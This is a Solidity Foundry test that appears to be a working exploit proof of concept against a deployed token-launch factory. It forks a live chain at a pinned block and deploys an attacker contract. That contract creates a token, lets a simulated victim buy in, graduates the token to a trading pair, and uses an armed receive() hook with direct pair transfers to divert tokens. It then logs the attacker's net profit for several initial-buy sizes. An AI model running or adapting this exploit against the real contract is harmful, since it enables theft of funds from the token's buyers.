// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWETH is IERC20 { function withdraw(uint256) external; }
interface IPair is IERC20 { function token0() external view returns(address); function getReserves() external view returns(uint112,uint112,uint32); }
interface IRouter { function swapExactTokensForETHSupportingFeeOnTransferTokens(uint,uint,address[] calldata,address,uint) external; }
interface IF {
 function createToken(string calldata,string calldata,uint256,address) external payable returns(address);
 function buy(address,uint256) external payable returns(uint256);
 function graduate(address) external;
 function curves(address) external view returns(uint256,uint256,uint256,uint256,uint256,uint256,uint256,bool,bool,address,address);
 function WETH() external view returns(address); function uniFactory() external view returns(address); function router() external view returns(address);
}
contract Ex {
 IF public immutable f; address public immutable owner; address public immutable recv; address public token; bool public armed;
 constructor(IF _f,address _r){f=_f;owner=msg.sender;recv=_r;}
 function create(uint256 b) external payable { require(msg.sender==owner); token=f.createToken{value:msg.value}("R","R",b,address(this)); }
 function graduate() external { f.graduate(token); }
 function arm() external { require(msg.sender==owner); armed=true; }
 function sellDirect(address p,uint256 a) external { require(msg.sender==owner); IERC20(token).transfer(p,a); }
 function sweep(address to) external { require(msg.sender==owner); IERC20(token).transfer(to,IERC20(token).balanceOf(address(this))); }
 receive() external payable { if(armed && msg.sender==token){ armed=false; uint bal=IERC20(token).balanceOf(address(this)); if(bal>0) IERC20(token).transfer(recv,bal); } }
}
contract VictimSizing is Test {
 address constant F1=0x653a69C1Fc844bf6596A322a05E07151E36F46f4;
 address constant ATT=address(0xA11CE); address constant VIC=address(0xB0B); address constant RECV=address(0xBEEF);
 uint256 constant PIN=145_900_999;
 function _path(address a,address b) internal pure returns(address[] memory p){p=new address[](2);p[0]=a;p[1]=b;}
 function _sell(address who,address token,address router,address weth,uint256 amt) internal { vm.startPrank(who); IERC20(token).approve(router,type(uint256).max); IRouter(router).swapExactTokensForETHSupportingFeeOnTransferTokens(amt,0,_path(token,weth),who,block.timestamp); vm.stopPrank(); }
 function _run(uint256 initB) internal {
  vm.createSelectFork("https://robinhood.drpc.org",PIN);
  vm.deal(ATT,10 ether); vm.deal(VIC,20 ether);
  IF f=IF(F1); address weth=f.WETH(); address router=f.router();
  vm.prank(ATT); Ex ex=new Ex(f,RECV);
  uint256 start=ATT.balance+RECV.balance+address(ex).balance;
  vm.prank(ATT); ex.create{value:initB}(initB);
  address token=ex.token();
  vm.prank(VIC); f.buy{value:15 ether}(token,0);
  vm.prank(ATT); ex.graduate();
  IPair pair=IPair(f.uniFactory()); address p=address(0); // not used
  // compute pair via create2? use ex? skip; use getPair via interface
  // sell 1/3 from ex to pair
  // Need pair address: getPair(uniFactory)
  (bool ok,bytes memory dat)=f.uniFactory().staticcall(abi.encodeWithSignature("getPair(address,address)",token,weth));
  require(ok); p=abi.decode(dat,(address));
  uint bal=IERC20(token).balanceOf(address(ex));
  vm.prank(ATT); ex.sellDirect(p,bal/3);
  vm.prank(ATT); ex.arm();
  vm.prank(ATT); ex.sellDirect(p,1e12);
  uint rb=IERC20(token).balanceOf(RECV); if(rb>0) _sell(RECV,token,router,weth,rb);
  uint eb=IERC20(token).balanceOf(address(ex)); if(eb>0){ vm.prank(ATT); ex.sweep(ATT); _sell(ATT,token,router,weth,eb);}
  uint end=ATT.balance+RECV.balance+address(ex).balance;
  emit log_named_uint("initBuy",initB);
  emit log_named_uint("exTokens",bal);
  emit log_named_int("netDelta",int256(end)-int256(start));
 }
 function test_i001() public { _run(0.01 ether); }
 function test_i0001() public { _run(0.001 ether); }
 function test_i01() public { _run(0.1 ether); }
}
